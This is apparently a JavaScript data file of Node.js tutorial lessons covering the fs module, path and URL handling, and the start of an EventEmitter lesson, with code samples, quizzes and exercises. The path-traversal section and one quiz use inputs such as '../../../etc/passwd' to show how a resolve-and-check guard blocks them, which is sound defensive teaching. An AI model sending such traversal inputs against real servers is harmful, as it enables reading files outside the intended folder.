// Node.js lessons — 🧰 Core modules (core).
(function (SD) {
  'use strict';
  SD.ndAdd([

    // ───────────────────────────── fs ─────────────────────────────

    {
      id: 'fs',
      stage: 'core',
      level: 1,
      e: '📁',
      title: 'fs — working with the file system',
      one: 'The <code>node:fs</code> module reads, writes, lists, moves and watches files — in callback, promise and synchronous flavours.',
      why: 'Almost every Node program touches files: config, uploads, logs, caches, build output. The bugs are always the same — a sync call that freezes a busy server, a half-written JSON file after a crash, an <code>ENOENT</code> nobody handled, a 2 GB file read into memory, or <code>EMFILE</code> from opening 50,000 files at once. Learn the handful of APIs and patterns below and you avoid all of them.',
      analogy: { e: '🗄️', t: 'The file system is a big filing cabinet run by a clerk (the operating system). <code>fs</code> is how you send the clerk requests. You can wait at the desk until the clerk returns (sync), leave a phone number (callback), or take a ticket you can await (promise). Waiting at the desk is fine when you are the only customer — not when a queue of web requests is behind you.' },
      sections: [
        {
          h: 'Three flavours of the same API',
          p: '<p>Every <code>fs</code> operation comes in up to three styles that do the same work:</p><ul><li><b>Promise</b> — <code>import { readFile } from \'node:fs/promises\'</code>. The modern default: works with <code>async/await</code> and <code>try/catch</code>.</li><li><b>Callback</b> — <code>fs.readFile(path, cb)</code>. The original style, with an error-first callback <code>(err, data)</code>. Still everywhere in older code.</li><li><b>Sync</b> — <code>fs.readFileSync(path)</code>. Blocks the whole thread until the disk answers.</li></ul><p>The promise and callback versions run on libuv’s <b>thread pool</b>, so the event loop keeps serving other work while the disk is busy. The sync version stops <i>everything</i> — every request, every timer — until it returns.</p>',
          code: `import fs from 'node:fs';                     // CommonJS: require('node:fs')
import { readFile } from 'node:fs/promises';   // CommonJS: require('node:fs/promises')

// 1. promise (preferred)
const text = await readFile('config.json', 'utf8');

// 2. callback (legacy, still common)
fs.readFile('config.json', 'utf8', (err, text) => {
  if (err) return console.error(err);
  console.log(text);
});

// 3. sync (blocks the event loop until done)
const text2 = fs.readFileSync('config.json', 'utf8');`,
          lang: 'mjs',
          tip: '<b>When is sync OK?</b> At <b>startup</b> (reading config before the server listens), in <b>CLI tools and build scripts</b> that do one thing at a time, and in tests. <b>Never</b> inside a request handler, a queue consumer, or anything that runs while other work is waiting.',
        },
        {
          h: 'Reading and writing whole files',
          p: '<p><code>readFile</code> returns a <b>Buffer</b> unless you pass an encoding like <code>\'utf8\'</code>, in which case you get a string. <code>writeFile</code> creates the file or <b>replaces</b> it entirely; <code>appendFile</code> adds to the end. Both accept strings, Buffers and typed arrays.</p>',
          code: `import { readFile, writeFile, appendFile, mkdir } from 'node:fs/promises';

await mkdir('data/logs', { recursive: true });   // like "mkdir -p": no error if it exists
await writeFile('data/config.json', JSON.stringify({ port: 3000 }, null, 2));
await appendFile('data/logs/app.log', 'server started\\n');
await appendFile('data/logs/app.log', 'GET /health 200\\n');

const config = JSON.parse(await readFile('data/config.json', 'utf8'));
console.log(config.port);

const log = await readFile('data/logs/app.log', 'utf8');
console.log(log.trim().split('\\n'));

const raw = await readFile('data/config.json');  // no encoding → Buffer
console.log(Buffer.isBuffer(raw), raw.length);`,
          lang: 'mjs',
          out: `3000
[ 'server started', 'GET /health 200' ]
true 18`,
          tip: 'Useful flags: <code>writeFile(f, data, { flag: \'wx\' })</code> fails with <code>EEXIST</code> instead of overwriting; <code>{ flag: \'a\' }</code> appends. Relative paths resolve against <code>process.cwd()</code>, <b>not</b> the script’s folder — see the path lesson.',
        },
        {
          h: 'Directories, metadata, moving and deleting',
          p: '<ul><li><code>mkdir(dir, { recursive: true })</code> — create a directory and any missing parents.</li><li><code>readdir(dir, { withFileTypes: true })</code> — returns <code>Dirent</code> objects so you can call <code>isFile()</code>/<code>isDirectory()</code> without a separate <code>stat</code> per entry. Add <code>recursive: true</code> to walk the whole tree.</li><li><code>stat(path)</code> — size, timestamps, type. <code>lstat</code> does not follow symlinks.</li><li><code>rename(from, to)</code> — move or rename (same file system).</li><li><code>rm(path, { recursive: true, force: true })</code> — like <code>rm -rf</code>. <code>force</code> ignores “does not exist”.</li><li><code>cp(src, dest, { recursive: true })</code> — copy a whole directory tree.</li></ul>',
          code: `import { mkdir, writeFile, readdir, stat, rename, rm } from 'node:fs/promises';

await mkdir('site/assets', { recursive: true });
await writeFile('site/index.html', '<h1>Hi</h1>');

// order of entries is not guaranteed by the OS — sort if it matters
const entries = await readdir('site', { withFileTypes: true });
for (const e of entries.sort((a, b) => a.name.localeCompare(b.name))) {
  console.log(e.name, e.isDirectory() ? 'dir' : 'file');
}

const info = await stat('site/index.html');
console.log(info.size, info.isFile(), info.mtime instanceof Date);

await rename('site/index.html', 'site/home.html');
console.log((await readdir('site')).sort());

await rm('site', { recursive: true, force: true });`,
          lang: 'mjs',
          out: `assets dir
index.html file
11 true true
[ 'assets', 'home.html' ]`,
        },
        {
          h: 'Errors are data: ENOENT, EEXIST, EACCES, EMFILE',
          p: '<p>File system errors carry a string <code>err.code</code> from the OS, plus <code>err.syscall</code> and <code>err.path</code>. Branch on the <b>code</b>, never on the message text.</p><table class="cmp-table"><tr><th>Code</th><th>Meaning</th><th>Typical fix</th></tr><tr><td><code>ENOENT</code></td><td>No such file or directory</td><td>Treat as “not found” (defaults, 404), or create it</td></tr><tr><td><code>EEXIST</code></td><td>Already exists</td><td>Expected with <code>wx</code> flag / non-recursive mkdir</td></tr><tr><td><code>EACCES</code> / <code>EPERM</code></td><td>Permission denied / not permitted</td><td>Fix ownership or permissions; don’t run as root to “fix” it</td></tr><tr><td><code>EISDIR</code> / <code>ENOTDIR</code></td><td>Expected a file but got a directory (or vice versa)</td><td>Check the path</td></tr><tr><td><code>EMFILE</code></td><td>Too many open files (per-process limit)</td><td>Limit concurrency; close handles; use streams</td></tr><tr><td><code>ENOSPC</code></td><td>Disk full</td><td>Alert; clean up temp files</td></tr></table>',
          code: `import { readFile, mkdir } from 'node:fs/promises';

async function loadConfig(file) {
  try {
    return JSON.parse(await readFile(file, 'utf8'));
  } catch (err) {
    if (err.code === 'ENOENT') return {};   // missing file → use defaults
    throw err;                              // anything else is a real problem
  }
}
console.log(await loadConfig('settings.json'));

try {
  await readFile('missing.json', 'utf8');
} catch (err) {
  console.log(err.code, err.syscall, err.path);
}

await mkdir('tmpdir', { recursive: true });
try {
  await mkdir('tmpdir');                    // without recursive: fails if present
} catch (err) {
  console.log(err.code);
}`,
          lang: 'mjs',
          out: `{}
ENOENT open missing.json
EEXIST`,
          tip: '<code>EMFILE</code> usually comes from <code>Promise.all(files.map(f =&gt; readFile(f)))</code> over thousands of files. Process them in batches or with a concurrency limit (see the concurrency lesson).',
        },
        {
          h: 'The atomic write pattern: write a temp file, then rename',
          p: '<p><code>writeFile</code> is <b>not atomic</b>. If the process crashes or the power goes out halfway, you are left with a truncated file — and a corrupt <code>state.json</code> that crashes the app on the next start. The fix: write the full content to a temporary file <b>in the same directory</b>, then <code>rename</code> it over the target. On POSIX file systems a rename within one file system replaces the target atomically: readers see the old file or the new one, never half of each.</p>',
          code: `import { writeFile, rename, readFile, rm } from 'node:fs/promises';
import { randomBytes } from 'node:crypto';
import path from 'node:path';

async function writeFileAtomic(file, data) {
  const tmp = path.join(path.dirname(file),
    \`.\${path.basename(file)}.\${randomBytes(4).toString('hex')}.tmp\`);
  try {
    await writeFile(tmp, data, { flush: true });  // flush: fsync the data before closing
    await rename(tmp, file);                       // atomic swap (same file system)
  } catch (err) {
    await rm(tmp, { force: true });                // don't leave junk behind
    throw err;
  }
}

await writeFileAtomic('state.json', JSON.stringify({ lastId: 42 }));
console.log(await readFile('state.json', 'utf8'));`,
          lang: 'mjs',
          out: `{"lastId":42}`,
          tip: 'The temp file must be on the <b>same file system</b> as the target — renaming across devices (e.g. from <code>/tmp</code> to a mounted volume) fails with <code>EXDEV</code>. That’s why the temp file goes next to the target. The npm package <code>write-file-atomic</code> implements the same idea with more edge cases handled.',
        },
        {
          h: 'File handles: random access and explicit closing',
          p: '<p><code>open()</code> gives you a <code>FileHandle</code> for repeated reads/writes at specific positions — reading a header, patching bytes, tailing a log. Every handle uses an OS file descriptor, so <b>always close it</b>, ideally in <code>finally</code>. In Node 24 you can also use <code>await using</code>, which closes the handle automatically when the block ends.</p>',
          code: `import { open, writeFile } from 'node:fs/promises';

await writeFile('big.bin', Buffer.alloc(1024, 7));   // 1 KB of byte 7

const fh = await open('big.bin', 'r');
try {
  const buf = Buffer.alloc(16);
  const { bytesRead } = await fh.read(buf, 0, 16, 1000);  // 16 bytes from offset 1000
  console.log(bytesRead, buf[0]);
  console.log((await fh.stat()).size);
} finally {
  await fh.close();                                  // never leak descriptors
}

{
  await using h = await open('big.bin');             // explicit resource management
  console.log((await h.read(Buffer.alloc(4), 0, 4, 0)).bytesRead);
}                                                    // h.close() runs here automatically`,
          lang: 'mjs',
          out: `16 7
1024
4`,
        },
        {
          h: 'Watching files (and why fs.watch is quirky)',
          p: '<p><code>fs.watch</code> uses the OS’s native notifications (inotify, FSEvents, ReadDirectoryChangesW), so it is cheap — but its behaviour differs by platform:</p><ul><li>One save can fire <b>several</b> events (editors write a temp file and rename it). Debounce.</li><li>Event types are only <code>\'rename\'</code> (appeared/disappeared) and <code>\'change\'</code>. Creating a file usually shows up as <code>rename</code>.</li><li><code>filename</code> may be missing on some platforms.</li><li>Watching a file that is replaced by rename can silently stop working — watch the <b>directory</b> instead.</li><li>Network drives and some containers/VMs don’t deliver events at all. <code>fs.watchFile</code> (polling with <code>stat</code>) works there but is slower.</li></ul><p>For anything serious (dev servers, build tools) use a library like <b>chokidar</b>, or just <code>node --watch</code> to restart your app on changes.</p>',
          code: `import { watch } from 'node:fs/promises';

const ac = new AbortController();
let timer;

try {
  for await (const { eventType, filename } of watch('./config', { signal: ac.signal })) {
    clearTimeout(timer);                          // debounce bursts of events
    timer = setTimeout(() => console.log('reload config:', eventType, filename), 100);
  }
} catch (err) {
  if (err.name !== 'AbortError') throw err;       // ac.abort() ends the loop
}`,
          lang: 'mjs',
        },
        {
          h: 'Finding files with glob, and big files → streams',
          p: '<p><code>fs.glob</code> / <code>fs.promises.glob</code> matches shell-style patterns like <code>src/**/*.js</code>. It was added in Node 22 (experimental at first) and is usable without warnings in Node 24; on older versions use the <code>fast-glob</code> or <code>glob</code> packages.</p><p><code>readFile</code> loads the <b>whole</b> file into memory. That’s fine for config and templates, terrible for a 2 GB log or CSV export (a single Buffer can’t even exceed a few GB). Stream large files chunk by chunk with <code>createReadStream</code> — the streams lesson covers it in depth.</p>',
          code: `import { glob } from 'node:fs/promises';
import { createReadStream } from 'node:fs';
import { createInterface } from 'node:readline';

// every test file under src/, as an async iterator
for await (const file of glob('src/**/*.test.js')) {
  console.log('found', file);
}

// count lines of a huge log with constant memory (~64 KB at a time)
let lines = 0;
const rl = createInterface({ input: createReadStream('huge.log'), crlfDelay: Infinity });
for await (const _line of rl) lines++;
console.log(lines);`,
          lang: 'mjs',
        },
      ],
      gotchas: [
        'Relative paths in <code>fs</code> calls are resolved against <code>process.cwd()</code> — the directory you <i>launched</i> Node from — not the file containing the code. Run the script from another folder and <code>readFile(\'data.json\')</code> fails with <code>ENOENT</code>. Build paths from <code>import.meta.dirname</code> / <code>__dirname</code>.',
        '<code>fs.exists()</code> is deprecated and “check then act” is a race: the file can vanish between the check and the read. Just try the operation and handle <code>ENOENT</code>.',
        '<code>readFile</code> without an encoding returns a <b>Buffer</b>. <code>JSON.parse(buffer)</code> happens to work (it calls <code>toString()</code>), but string methods like <code>.split()</code> will not.',
        '<code>writeFile</code> is not atomic. A crash mid-write leaves a truncated file — use write-temp-then-rename for anything important.',
        '<code>rm(dir)</code> on a non-empty directory fails without <code>recursive: true</code>; <code>force: true</code> makes a missing path a no-op instead of <code>ENOENT</code>.',
        '<code>fs.watch</code> fires duplicate events, reports file creation as <code>rename</code>, and doesn’t work on many network/virtual file systems. Debounce, or use chokidar.',
      ],
      tryit: [
        { task: 'Write <code>loadJson(file, fallback)</code> that returns the parsed JSON, returns <code>fallback</code> if the file doesn’t exist, and rethrows any other error (including invalid JSON).', sol: `import { readFile } from 'node:fs/promises';

export async function loadJson(file, fallback) {
  try {
    return JSON.parse(await readFile(file, 'utf8'));
  } catch (err) {
    if (err.code === 'ENOENT') return fallback;
    throw err;
  }
}`, lang: 'mjs' },
        { task: 'Print the total size in bytes of all <code>.log</code> files directly inside <code>./logs</code>.', hint: 'Use <code>readdir</code> with <code>withFileTypes</code>, filter files by extension, then <code>stat</code> each one.', sol: `import { readdir, stat } from 'node:fs/promises';
import path from 'node:path';

const dir = './logs';
const entries = await readdir(dir, { withFileTypes: true });
const logs = entries.filter((e) => e.isFile() && path.extname(e.name) === '.log');
const sizes = await Promise.all(logs.map((e) => stat(path.join(dir, e.name)).then((s) => s.size)));
console.log(sizes.reduce((a, b) => a + b, 0), 'bytes');`, lang: 'mjs' },
        { task: 'Implement a tiny lock file: create <code>app.lock</code> only if it doesn’t exist, and print “already running” if it does.', hint: 'The <code>wx</code> flag makes creation fail with <code>EEXIST</code> — atomically.', sol: `import { writeFile } from 'node:fs/promises';

try {
  await writeFile('app.lock', String(process.pid), { flag: 'wx' });
  console.log('lock acquired');
} catch (err) {
  if (err.code === 'EEXIST') console.log('already running');
  else throw err;
}`, lang: 'mjs' },
        { task: 'Save a counter to <code>counter.json</code> safely: read it (default 0), add 1, and write it back atomically.', sol: `import { readFile, writeFile, rename } from 'node:fs/promises';

let n = 0;
try { n = JSON.parse(await readFile('counter.json', 'utf8')).n; } catch (e) { if (e.code !== 'ENOENT') throw e; }
await writeFile('counter.json.tmp', JSON.stringify({ n: n + 1 }));
await rename('counter.json.tmp', 'counter.json');
console.log('counter is now', n + 1);`, lang: 'mjs' },
      ],
      quiz: [
        { q: 'Your Express route calls <code>fs.readFileSync</code> on a 50 MB file per request. What happens under load?', opts: ['Nothing — sync calls run on the thread pool', 'Every other request waits while each read completes, because the event loop is blocked', 'Node automatically converts it to an async call', 'Only that one request is slow'], a: 1, why: 'Sync fs calls run on the main thread and block the event loop; no other JavaScript (other requests, timers) runs until the read finishes.' },
        { q: 'What does <code>await readFile(\'a.json\')</code> (no encoding) resolve to?', opts: ['A string', 'A parsed object', 'A Buffer', 'A FileHandle'], a: 2, why: 'Without an encoding, readFile returns raw bytes as a Buffer. Pass <code>\'utf8\'</code> to get a string.' },
        { q: 'Which pattern prevents a half-written config file after a crash?', opts: ['Calling writeFile twice', 'Writing to a temp file in the same directory, then rename() over the target', 'Using appendFile', 'Using writeFileSync instead of writeFile'], a: 1, why: 'rename() within one file system is atomic: readers see either the old or the new file. writeFileSync is just as non-atomic as writeFile.' },
        { q: 'A batch job does <code>Promise.all</code> over 80,000 <code>readFile</code> calls and fails. Which error code is most likely?', opts: ['ENOENT', 'EACCES', 'EMFILE', 'EEXIST'], a: 2, why: 'EMFILE means the process hit its limit on open file descriptors. Limit concurrency instead of opening everything at once.' },
        { q: 'You run <code>node scripts/seed.js</code> from the project root, and the script does <code>readFile(\'data.json\')</code>. Where does Node look?', opts: ['scripts/data.json', './data.json in the project root (process.cwd())', 'The user’s home directory', 'Next to the node binary'], a: 1, why: 'Relative fs paths resolve against process.cwd(), the directory the command was run from — not the script’s own folder.' },
        { q: 'What is the best way to check whether a file exists before reading it?', opts: ['fs.exists()', 'stat() first, then readFile()', 'Just call readFile() and handle ENOENT', 'Read the directory listing'], a: 2, why: 'Check-then-act is a race condition and doubles the syscalls. Attempt the operation and handle the error code.' },
      ],
      keywords: ['fs/promises', 'readFile', 'writeFile', 'Dirent', 'stat', 'ENOENT', 'EMFILE', 'atomic rename', 'FileHandle', 'fs.watch', 'fs.glob'],
      docs: [
        ['File system — Node.js docs', 'https://nodejs.org/api/fs.html'],
        ['Common system errors', 'https://nodejs.org/api/errors.html#common-system-errors'],
        ['Reading files with Node.js', 'https://nodejs.org/en/learn/manipulating-files/reading-files-with-nodejs'],
      ],
      related: ['path-url', 'streams', 'buffers', 'libuv-threadpool', 'blocking-vs-nonblocking'],
    },

    // ───────────────────────────── path-url ─────────────────────────────

    {
      id: 'path-url',
      stage: 'core',
      level: 1,
      e: '🧭',
      title: 'path & URL — building paths and links correctly',
      one: '<code>node:path</code> joins and picks apart file paths portably; <code>URL</code> and <code>URLSearchParams</code> do the same for web addresses — and both keep user input from escaping where it should go.',
      why: 'String-concatenating paths (<code>dir + \'/\' + file</code>) breaks on Windows, doubles slashes, and — worst of all — lets a request for <code>../../etc/passwd</code> read files outside your uploads folder. Hand-built query strings break on <code>&amp;</code> and spaces. The built-in tools handle all of it, and they are a common interview topic (“join vs resolve?”).',
      analogy: { e: '🗺️', t: '<code>path.join</code> is giving directions step by step: “go into uploads, then avatars”. <code>path.resolve</code> is a GPS that always gives you a full street address starting from where you stand — and if one step is already a full address, it throws away everything before it.' },
      sections: [
        {
          h: 'path.join vs path.resolve',
          p: '<ul><li><code>path.join(...parts)</code> glues segments with the platform separator and <b>normalizes</b> the result (removes <code>.</code>, resolves <code>..</code>, collapses double slashes). The result may still be relative.</li><li><code>path.resolve(...parts)</code> works right-to-left until it has an <b>absolute</b> path, prepending <code>process.cwd()</code> if needed. An absolute segment “resets” everything before it.</li></ul>',
          code: `const path = require('node:path');

console.log(path.join('uploads', 'avatars', '..', 'docs', 'cv.pdf'));
console.log(path.join('/srv/app', '/etc/passwd'));      // join just glues
console.log(path.resolve('/srv/app', '/etc/passwd'));   // resolve restarts at an absolute segment
console.log(path.resolve('/srv/app', 'public', './img/logo.png'));
console.log(path.relative('/srv/app/src', '/srv/app/public/index.html'));
console.log(path.normalize('/srv//app/./src/../public/'));`,
          out: `uploads/docs/cv.pdf
/srv/app/etc/passwd
/etc/passwd
/srv/app/public/img/logo.png
../public/index.html
/srv/app/public/`,
          tip: 'Rule of thumb: <code>resolve</code> when you need a real absolute location on disk (e.g. config, static roots); <code>join</code> when combining a known base with sub-paths. Outputs above are POSIX (macOS/Linux); on Windows you’d see backslashes.',
        },
        {
          h: 'Taking paths apart: basename, extname, dirname, parse',
          p: '<p>Never split paths with <code>.split(\'/\')</code> — use the helpers. Note that <code>extname</code> only returns the <b>last</b> extension, and a dotfile like <code>.env</code> has <b>no</b> extension.</p>',
          code: `const path = require('node:path');
const file = '/home/ana/reports/2026-q3.final.csv';

console.log(path.basename(file));           // name with extension
console.log(path.basename(file, '.csv'));   // strip a known extension
console.log(path.extname(file));            // only the LAST extension
console.log(path.dirname(file));
console.log(path.parse(file));
console.log(path.format({ dir: '/tmp', name: 'out', ext: '.json' }));
console.log(JSON.stringify(path.extname('.env')), path.extname('archive.tar.gz'));`,
          out: `2026-q3.final.csv
2026-q3.final
.csv
/home/ana/reports
{
  root: '/',
  dir: '/home/ana/reports',
  base: '2026-q3.final.csv',
  ext: '.csv',
  name: '2026-q3.final'
}
/tmp/out.json
"" .gz`,
        },
        {
          h: 'Cross-platform paths: sep, posix and win32',
          p: '<p>Windows uses <code>\\</code> and drive letters; POSIX uses <code>/</code>. The <code>path</code> module follows the OS it runs on. When you need a specific style regardless of OS — e.g. building URL-ish paths for S3 keys or a zip file — use <code>path.posix</code> or <code>path.win32</code> explicitly.</p><ul><li><code>path.sep</code> — <code>/</code> or <code>\\</code>.</li><li><code>path.delimiter</code> — the <code>PATH</code> env-var separator: <code>:</code> or <code>;</code>.</li><li><code>path.isAbsolute(p)</code> — is it absolute?</li></ul>',
          code: `const path = require('node:path');

console.log(path.sep, path.delimiter);                      // on macOS/Linux
console.log(path.win32.join('C:\\\\app', 'logs', 'out.log'));
console.log(path.posix.join('/app', 'logs', 'out.log'));
console.log(path.isAbsolute('./x'), path.isAbsolute('/x'));

// S3 object keys always use "/", even when the code runs on Windows:
console.log(path.posix.join('invoices', '2026', 'inv-001.pdf'));`,
          out: `/ :
C:\\app\\logs\\out.log
/app/logs/out.log
false true
invoices/2026/inv-001.pdf`,
        },
        {
          h: '__dirname vs import.meta.dirname (and fileURLToPath)',
          p: '<p>In <b>CommonJS</b>, every module has <code>__dirname</code> and <code>__filename</code>. In <b>ES modules</b> those don’t exist — you get <code>import.meta.url</code>, a <code>file://</code> URL. Since Node 20.11 (and in all of 22/24) ESM also has <code>import.meta.dirname</code> and <code>import.meta.filename</code> as plain paths. On older versions, convert with <code>fileURLToPath</code>.</p><p><b>Never</b> do <code>new URL(import.meta.url).pathname</code> to get a path: it keeps <code>%20</code> escapes and breaks on Windows drive letters.</p>',
          code: `// ESM (file.mjs)
import path from 'node:path';
import { fileURLToPath, pathToFileURL } from 'node:url';

const here = import.meta.dirname;                         // Node 20.11+
const hereOld = path.dirname(fileURLToPath(import.meta.url)); // works everywhere
console.log(here === hereOld);

const templates = path.join(import.meta.dirname, 'templates'); // independent of cwd

console.log(pathToFileURL('/tmp/my report.txt').href);
console.log(fileURLToPath('file:///tmp/my%20report.txt'));

// CommonJS equivalent:
// const templates = path.join(__dirname, 'templates');`,
          lang: 'mjs',
          out: `true
file:///tmp/my%20report.txt
/tmp/my report.txt`,
          tip: '<code>process.cwd()</code> is where the user ran the command; <code>__dirname</code>/<code>import.meta.dirname</code> is where the code file lives. Load your <b>own</b> assets relative to the code file; resolve <b>user-supplied</b> CLI paths relative to cwd.',
        },
        {
          h: 'URL: parsing and building web addresses',
          p: '<p><code>URL</code> is the same WHATWG class browsers have, and it’s global in Node. It parses every part of an address and percent-encodes for you. The two-argument form <code>new URL(relative, base)</code> resolves links exactly like a browser does. The old <code>url.parse()</code> is deprecated — don’t use it for new code.</p>',
          code: `const url = new URL('https://api.example.com:8443/v1/users?page=2&tag=node&tag=js#top');

console.log(url.protocol, url.hostname, url.port);
console.log(url.pathname, url.search, url.hash);
console.log(url.searchParams.get('page'));      // always a string (or null)
console.log(url.searchParams.getAll('tag'));

url.searchParams.set('page', '3');
url.searchParams.append('q', 'café & croissants');
console.log(url.href);

console.log(new URL('../avatars/me.png', 'https://cdn.example.com/img/users/').href);`,
          out: `https: api.example.com 8443
/v1/users ?page=2&tag=node&tag=js #top
2
[ 'node', 'js' ]
https://api.example.com:8443/v1/users?page=3&tag=node&tag=js&q=caf%C3%A9+%26+croissants#top
https://cdn.example.com/img/avatars/me.png`,
        },
        {
          h: 'URLSearchParams: query strings without bugs',
          p: '<p><code>URLSearchParams</code> builds and parses <code>a=1&amp;b=2</code> strings with correct encoding. It accepts an object, an array of pairs, or a string. Values come back as <b>strings</b> — convert numbers yourself. <code>URL.canParse()</code> checks validity without a try/catch; an invalid URL throws a <code>TypeError</code> with code <code>ERR_INVALID_URL</code>.</p>',
          code: `const qs = new URLSearchParams({ q: 'node streams', limit: 20, sort: 'desc' });
console.log(qs.toString());
console.log(\`https://api.example.com/search?\${qs}\`);

// duplicate keys: Object.fromEntries keeps only the last one
console.log(Object.fromEntries(new URLSearchParams('a=1&b=two&a=3')));

console.log(URL.canParse('not a url'), URL.canParse('/x', 'https://ex.com'));
try { new URL('/relative/only'); } catch (e) { console.log(e.code); }`,
          out: `q=node+streams&limit=20&sort=desc
https://api.example.com/search?q=node+streams&limit=20&sort=desc
{ a: '3', b: 'two' }
false true
ERR_INVALID_URL`,
        },
        {
          h: 'Safe paths from user input: stopping path traversal',
          p: '<p>If a user can influence a path — a download name, an upload folder, a template name — they can send <code>../../../etc/passwd</code> or an absolute path. <code>path.join</code> happily normalizes that to a location <b>outside</b> your folder. This is <b>path traversal</b>, one of the OWASP classics.</p><p>The fix: resolve the final absolute path, then check it is still <b>inside</b> the root. Compare against <code>root + path.sep</code> so <code>/srv/app/uploads-evil</code> doesn’t pass a naive <code>startsWith(\'/srv/app/uploads\')</code>.</p>',
          code: `const path = require('node:path');
const ROOT = path.resolve('/srv/app/uploads');

function safeResolve(userPath) {
  const full = path.resolve(ROOT, userPath);
  if (full !== ROOT && !full.startsWith(ROOT + path.sep)) {
    throw new Error('Path traversal blocked: ' + userPath);
  }
  return full;
}

console.log(safeResolve('avatars/ana.png'));
for (const evil of ['../../../etc/passwd', '/etc/passwd', '../uploads-evil/x']) {
  try { safeResolve(evil); } catch (e) { console.log(e.message); }
}`,
          out: `/srv/app/uploads/avatars/ana.png
Path traversal blocked: ../../../etc/passwd
Path traversal blocked: /etc/passwd
Path traversal blocked: ../uploads-evil/x`,
          tip: 'Even better: don’t use user input as a path at all. Store uploads under a generated ID (<code>crypto.randomUUID()</code>) and keep the original filename in your database. Also reject NUL bytes and be aware that symlinks inside the root can still point outside it (check with <code>fs.realpath</code> if users can create links).',
        },
      ],
      gotchas: [
        '<code>path.join(\'/srv/app\', userInput)</code> is <b>not</b> safe: <code>../</code> segments walk out of the folder. Always resolve and verify the result stays inside the root.',
        '<code>path.resolve(\'/a\', \'/b\')</code> is <code>/b</code> — an absolute segment discards everything to its left. <code>path.join</code> would give <code>/a/b</code>.',
        '<code>__dirname</code> and <code>require</code> don’t exist in ES modules — you get <code>ReferenceError</code>. Use <code>import.meta.dirname</code> (Node 20.11+) or <code>fileURLToPath(import.meta.url)</code>.',
        '<code>new URL(import.meta.url).pathname</code> leaves <code>%20</code> in paths with spaces and gives <code>/C:/...</code> on Windows. Use <code>fileURLToPath</code>.',
        '<code>path.extname(\'archive.tar.gz\')</code> is <code>.gz</code>, and <code>path.extname(\'.env\')</code> is an empty string.',
        '<code>searchParams.get()</code> always returns a string or <code>null</code>: <code>?page=2</code> gives <code>\'2\'</code>, so <code>page + 1</code> is <code>\'21\'</code>.',
      ],
      tryit: [
        { task: 'In an ES module, load <code>./templates/email.html</code> relative to the <b>module file</b>, so it works no matter which directory the user runs Node from.', sol: `import { readFile } from 'node:fs/promises';
import path from 'node:path';

const file = path.join(import.meta.dirname, 'templates', 'email.html');
const html = await readFile(file, 'utf8');
console.log(html.length);`, lang: 'mjs' },
        { task: 'Write <code>buildSearchUrl(base, filters)</code> that adds every non-empty filter as a query parameter, e.g. <code>{ q: \'red shoes\', size: 42, color: \'\' }</code>.', sol: `function buildSearchUrl(base, filters) {
  const url = new URL(base);
  for (const [k, v] of Object.entries(filters)) {
    if (v !== '' && v != null) url.searchParams.set(k, String(v));
  }
  return url.href;
}
console.log(buildSearchUrl('https://shop.example.com/search', { q: 'red shoes', size: 42, color: '' }));
// https://shop.example.com/search?q=red+shoes&size=42` },
        { task: 'Turn <code>report.csv</code> into <code>report.json</code> in the same directory for any input path, using <code>path.parse</code> and <code>path.format</code>.', hint: 'Drop <code>base</code> so <code>name</code> + <code>ext</code> are used.', sol: `const path = require('node:path');
function swapExt(file, ext) {
  const { dir, name } = path.parse(file);
  return path.format({ dir, name, ext });
}
console.log(swapExt('/data/exports/report.csv', '.json')); // /data/exports/report.json` },
        { task: 'Write <code>safeJoin(root, userPath)</code> that returns the absolute path or throws if it escapes <code>root</code>. Test it with <code>\'a/b.txt\'</code>, <code>\'../x\'</code> and <code>\'/etc/hosts\'</code>.', sol: `const path = require('node:path');
function safeJoin(root, userPath) {
  const base = path.resolve(root);
  const full = path.resolve(base, userPath);
  if (full !== base && !full.startsWith(base + path.sep)) throw new Error('outside root');
  return full;
}
for (const p of ['a/b.txt', '../x', '/etc/hosts']) {
  try { console.log(safeJoin('/srv/files', p)); } catch (e) { console.log(p, '→', e.message); }
}` },
      ],
      quiz: [
        { q: 'What does <code>path.resolve(\'/srv/app\', \'/etc/passwd\')</code> return?', opts: ['/srv/app/etc/passwd', '/etc/passwd', '/srv/app', 'It throws'], a: 1, why: 'resolve processes right-to-left and stops at the first absolute path, so the result is /etc/passwd. join would have given /srv/app/etc/passwd.' },
        { q: 'In an ES module on Node 24, how do you get the directory of the current file?', opts: ['__dirname', 'process.cwd()', 'import.meta.dirname', 'require.main.path'], a: 2, why: '__dirname is CommonJS-only. import.meta.dirname (Node 20.11+) is the ESM equivalent; process.cwd() is the launch directory, which may be different.' },
        { q: 'A download handler does <code>res.sendFile(path.join(UPLOADS, req.query.name))</code>. What is the risk?', opts: ['None — join normalizes the path', 'Path traversal: name=../../etc/passwd reads files outside UPLOADS', 'It is only slow', 'join throws on user input'], a: 1, why: 'Normalizing resolves ../ segments, which lets the result leave the uploads folder. Resolve and check that the result starts with root + path.sep.' },
        { q: 'What is <code>new URL(\'https://x.com/?page=2\').searchParams.get(\'page\') + 1</code>?', opts: ['3', '\'21\'', 'NaN', 'null'], a: 1, why: 'Query parameter values are always strings, so + concatenates. Convert with Number() first.' },
        { q: 'Which correctly converts <code>import.meta.url</code> to a file path on every OS?', opts: ['new URL(import.meta.url).pathname', 'import.meta.url.slice(7)', 'fileURLToPath(import.meta.url)', 'decodeURI(import.meta.url)'], a: 2, why: 'fileURLToPath decodes percent-escapes and handles Windows drive letters and UNC paths; the others break on spaces or Windows.' },
        { q: 'What does <code>path.extname(\'backup.tar.gz\')</code> return?', opts: ['.tar.gz', '.tar', '.gz', 'gz'], a: 2, why: 'extname returns only the part from the last dot, including the dot.' },
      ],
      keywords: ['path.join', 'path.resolve', 'path.parse', 'path.sep', 'path.posix', 'import.meta.dirname', 'fileURLToPath', 'URL', 'URLSearchParams', 'path traversal'],
      docs: [
        ['Path — Node.js docs', 'https://nodejs.org/api/path.html'],
        ['URL — Node.js docs', 'https://nodejs.org/api/url.html'],
        ['import.meta — Node.js ESM docs', 'https://nodejs.org/api/esm.html#importmeta'],
        ['MDN: URL', 'https://developer.mozilla.org/en-US/docs/Web/API/URL'],
        ['OWASP: Path Traversal', 'https://owasp.org/www-community/attacks/Path_Traversal'],
      ],
      related: ['fs', 'modules-cjs-esm', 'security', 'process-env'],
    },

    // ───────────────────────────── events ─────────────────────────────

    {
      id: 'events',
      stage: 'core',
      level: 2,
      e: '📣',
      title: 'EventEmitter — Node’s publish/subscribe backbone',
      one: '<code>EventEmitter</code> lets an object announce named events and lets any number of listeners react — and it powers streams, HTTP servers, sockets and child processes.',
